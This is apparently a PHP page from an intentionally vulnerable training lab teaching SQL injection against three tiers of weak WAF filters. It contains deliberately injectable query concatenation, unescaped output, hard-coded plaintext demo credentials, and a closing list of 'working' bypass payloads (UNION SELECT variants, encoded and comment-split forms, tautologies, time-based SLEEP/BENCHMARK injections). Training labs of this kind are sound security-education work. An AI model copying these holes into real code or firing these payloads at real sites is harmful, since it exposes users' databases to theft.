<?php
// DVPS - SQLi WAF Bypass Lab
$vuln = $_GET['vuln'] ?? 'basic';
$id = $_GET['id'] ?? '1';

// Vulnerable database
$pdo = new PDO('sqlite:sqli_protected.db');
$pdo->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
$pdo->exec("CREATE TABLE IF NOT EXISTS users (id INTEGER PRIMARY KEY, username TEXT, password TEXT)");
$pdo->exec("INSERT OR IGNORE INTO users VALUES (1, 'admin', 'superadmin123')");
$pdo->exec("INSERT OR IGNORE INTO users VALUES (2, 'user', 'password123')");

// Security filters
function basic_sqli_filter($input) {
    $filtered = $input;
    $blacklist = ['union', 'select', 'insert', 'update', 'delete', 'drop', 'or', 'and'];
    foreach ($blacklist as $keyword) {
        $filtered = str_ireplace($keyword, '', $filtered);
    }
    return $filtered;
}

function advanced_sqli_filter($input) {
    $filtered = $input;
    // Pattern-based filtering
    $patterns = [
        '/union\s+select/i',
        '/select.*from/i',
        '/insert\s+into/i',
        '/update.*set/i',
        '/delete\s+from/i',
        '/drop\s+table/i',
        '/or\s+1=1/i',
        '/and\s+1=1/i',
        '/;\s*--/',
        '/\-\-/',
        '/#/'
    ];

    foreach ($patterns as $pattern) {
        $filtered = preg_replace($pattern, '[BLOCKED]', $filtered);
    }

    return $filtered;
}

function waf_sqli_filter($input) {
    $filtered = $input;
    // Comprehensive WAF rules
    $rules = [
        // SQL keywords
        '/(union\s+select|select\s+from|insert\s+into)/is',
        // Comments
        '/(--|\#|\/\*)/',
        // Operators
        '/(\s+or\s+|\s+and\s+)/i',
        // Functions
        '/(sleep|benchmark|load_file|outfile)/i',
        // Encoding attempts
        '/(char|hex|unhex|concat)/i',
        // Union variations
        '/(union\s*\(\s*select|union\s*all\s*select)/is'
    ];

    foreach ($rules as $rule) {
        if (preg_match($rule, $filtered)) {
            return 'BLOCKED_BY_WAF';
        }
    }

    // Length limit
    if (strlen($filtered) > 100) {
        return 'INPUT_TOO_LONG';
    }

    return $filtered;
}

$result = null;
$error = '';
$filtered_id = $id;

try {
    switch($vuln) {
        case 'basic':
            $filtered_id = basic_sqli_filter($id);
            $query = "SELECT * FROM users WHERE id = " . $filtered_id;
            $result = $pdo->query($query);
            break;

        case 'advanced':
            $filtered_id = advanced_sqli_filter($id);
            if ($filtered_id === '[BLOCKED]') {
                $error = "SQL injection attempt blocked!";
            } else {
                $query = "SELECT * FROM users WHERE id = " . $filtered_id;
                $result = $pdo->query($query);
            }
            break;

        case 'waf':
            $filtered_id = waf_sqli_filter($id);
            if (in_array($filtered_id, ['BLOCKED_BY_WAF', 'INPUT_TOO_LONG'])) {
                $error = "WAF blocked the request: " . $filtered_id;
            } else {
                $query = "SELECT * FROM users WHERE id = " . $filtered_id;
                $result = $pdo->query($query);
            }
            break;
    }
} catch (Exception $e) {
    $error = $e->getMessage();
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>SQLi WAF Bypass Lab - DVPS</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="../../style.css">

</head>
<body>
    <div class="container">
        <h1>🛡️ SQLi WAF Bypass Lab</h1>
        <a href="../index.php">← Back to Protected Labs</a>

        <div class="vuln-type">
            <h3>Security Level: <?= ucfirst($vuln) ?> WAF</h3>

            <div class="bypass-list">
                <h4>WAF Bypass Techniques:</h4>
                <ul>
                    <li><strong>Case Manipulation:</strong> UnIoN SeLeCt</li>
                    <li><strong>White Space Alternatives:</strong> UNION%0ASELECT, UNION/**/SELECT</li>
                    <li><strong>URL Encoding:</strong> %55nion %53elect</li>
                    <strong>Double Encoding:</strong> %2555nion %2553elect</li>
                    <li><strong>Comment Injection:</strong> UNI/**/ON SEL/**/ECT</li>
                    <li><strong>Parameter Pollution:</strong> ?id=1&id=2 UNION SELECT</li>
                    <li><strong>Unicode Normalization:</strong> 𝑈𝑁𝐼𝑂𝑁 𝑆𝐸𝐿𝐸𝐶𝑇</li>
                    <li><strong>Function Splitting:</strong> CONCAT('user','name')</li>
                </ul>
            </div>
        </div>

        <div>
            <a href="?vuln=basic">Basic WAF</a> |
            <a href="?vuln=advanced">Advanced WAF</a> |
            <a href="?vuln=waf">Enterprise WAF</a>
        </div>

        <form method="GET">
            <input type="hidden" name="vuln" value="<?= $vuln ?>">
            User ID: <input type="text" name="id" value="<?= htmlspecialchars($id) ?>" style="width: 100%;">
            <button type="submit">Query</button>
        </form>

        <div class="vuln-type">
            <strong>Filtered Input:</strong> <?= htmlspecialchars($filtered_id) ?><br>
            <strong>Executed Query:</strong> SELECT * FROM users WHERE id = <?= htmlspecialchars($filtered_id) ?>
        </div>

        <?php if ($error): ?>
            <div class="error"><?= $error ?></div>
        <?php endif; ?>

        <?php if ($result): ?>
            <div class="result">
                <strong>Results:</strong><br>
                <?php while ($row = $result->fetch(PDO::FETCH_ASSOC)): ?>
                    ID: <?= $row['id'] ?><br>
                    Username: <?= $row['username'] ?><br>
                    Password: <?= $row['password'] ?><br>
                    <hr>
                <?php endwhile; ?>
            </div>
        <?php endif; ?>

        <div class="vuln-type">
            <h4>Working Bypass Payloads:</h4>
            <textarea style="width: 100%; height: 200px; font-family: monospace;">
# Basic WAF Bypass:
1 UNION SELECT 1,2,3
1 UniON SeLeCt 1,2,3
1 UNI/**/ON SEL/**/ECT 1,2,3

# Advanced WAF Bypass:
1%0AUNION%0ASELECT%0A1,2,3
1%55nion%20%53elect%201,2,3
1/*!50000UNION*//*!50000SELECT*/1,2,3

# Enterprise WAF Bypass:
1 AND 1=1
1 && 1=1
1 OR 1=1
1 || 1=1

# Comment Bypass:
1' UNION SELECT 1,2,3-- -
1' UNION SELECT 1,2,3#
1' UNION SELECT 1,2,3/*

# Function Bypass:
1 UNION SELECT CONCAT('user','name'),2,3
1 UNION SELECT CHAR(117,115,101,114),2,3

# Time-Based Blind:
1' AND SLEEP(5)-- -
1' AND BENCHMARK(5000000,MD5('test'))-- -
            </textarea>
        </div>
    </div>
</body>
</html>
